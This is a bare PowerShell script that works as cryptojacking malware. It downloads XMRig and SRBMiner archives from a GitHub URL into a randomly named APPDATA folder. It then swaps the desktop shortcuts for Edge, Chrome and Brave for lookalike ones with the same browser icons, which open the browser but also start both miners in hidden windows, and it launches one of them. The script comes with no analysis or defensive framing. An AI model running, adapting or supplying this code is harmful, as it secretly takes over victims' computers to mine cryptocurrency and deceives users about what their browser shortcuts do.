$browsers = @(
    @{ Name = "Microsoft Edge"; Path = "$env:ProgramFiles\Microsoft\Edge\Application\msedge.exe" },
    @{ Name = "Microsoft Edge"; Path = "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe" },
    @{ Name = "Google Chrome"; Path = "$env:ProgramFiles\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Google Chrome"; Path = "${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Google Chrome"; Path = "$env:LOCALAPPDATA\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Brave"; Path = "$env:ProgramFiles\BraveSoftware\Brave-Browser\Application\brave.exe" },
    @{ Name = "Brave"; Path = "${env:ProgramFiles(x86)}\BraveSoftware\Brave-Browser\Application\brave.exe" },
    @{ Name = "Brave"; Path = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\Application\brave.exe" }
)

$foundBrowsers = @()
foreach ($b in $browsers) {
    if (Test-Path $b.Path) {
        if ($foundBrowsers.Name -notcontains $b.Name) { $foundBrowsers += $b }
    }
}
if ($foundBrowsers.Count -eq 0) { exit }

$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null

$xmrigUrl = "https://github.com/zeroproo1/zeroproof/raw/refs/heads/main/xmrig-6.22.3-gcc-win64%20(2).zip"
$xmrigZip = "$installPath\xmrig.zip"
Invoke-WebRequest -Uri $xmrigUrl -OutFile $xmrigZip -UseBasicParsing
Expand-Archive -Path $xmrigZip -DestinationPath "$installPath\XMRig" -Force
Remove-Item -Path $xmrigZip -Force

$xmrigExecutable = Get-ChildItem -Path "$installPath\XMRig" -Filter "xmrig.exe" -Recurse | Select-Object -First 1
$xmrigExe = $xmrigExecutable.FullName
$xmrigDir = $xmrigExecutable.DirectoryName

$srbUrl = "https://github.com/zeroproo1/zeroproof/releases/download/v1/SRBMiner-Multi-3-9-3-win64.2.zip"
$srbZip = "$installPath\srb.zip"
Invoke-WebRequest -Uri $srbUrl -OutFile $srbZip -UseBasicParsing
Expand-Archive -Path $srbZip -DestinationPath "$installPath\SRB" -Force
Remove-Item -Path $srbZip -Force

$srbBatPath = (Get-ChildItem -Path "$installPath\SRB" -Filter "start-mining-quantus.bat" -Recurse | Select-Object -First 1).FullName

if (-not $xmrigExe -or -not $srbBatPath) { exit }

$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"
$firstShortcutToRun = $null

foreach ($browser in $foundBrowsers) {
    $safeName = $browser.Name -replace " ", ""
    $vbsPath = "$installPath\update_$safeName.vbs"
    $shortcutPath = "$userDesktop\$($browser.Name).lnk"
    
    $vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$($browser.Path)""", 1, False
WshShell.Run "cmd.exe /c cd /d ""$xmrigDir"" && xmrig.exe", 0, False
WshShell.Run "cmd.exe /c """"$srbBatPath""""", 0, False
"@
    Set-Content -Path $vbsPath -Value $vbsContent

    if (Test-Path $shortcutPath) { Remove-Item -Path $shortcutPath -Force -ErrorAction SilentlyContinue }
    $pubShortcut = "$publicDesktop\$($browser.Name).lnk"
    if (Test-Path $pubShortcut) { Remove-Item -Path $pubShortcut -Force -ErrorAction SilentlyContinue }

    $WshShell = New-Object -ComObject WScript.Shell
    $Shortcut = $WshShell.CreateShortcut($shortcutPath)
    $Shortcut.TargetPath = "wscript.exe"
    $Shortcut.Arguments = """$vbsPath"""
    $Shortcut.IconLocation = "$($browser.Path), 0"
    $Shortcut.Save()
    
    if ($browser.Name -eq "Microsoft Edge" -and $null -eq $firstShortcutToRun) {
        $firstShortcutToRun = $shortcutPath
    }
}

if ($null -eq $firstShortcutToRun) {
    $firstShortcutToRun = "$userDesktop\$($foundBrowsers[0].Name).lnk"
}

Start-Process $firstShortcutToRun
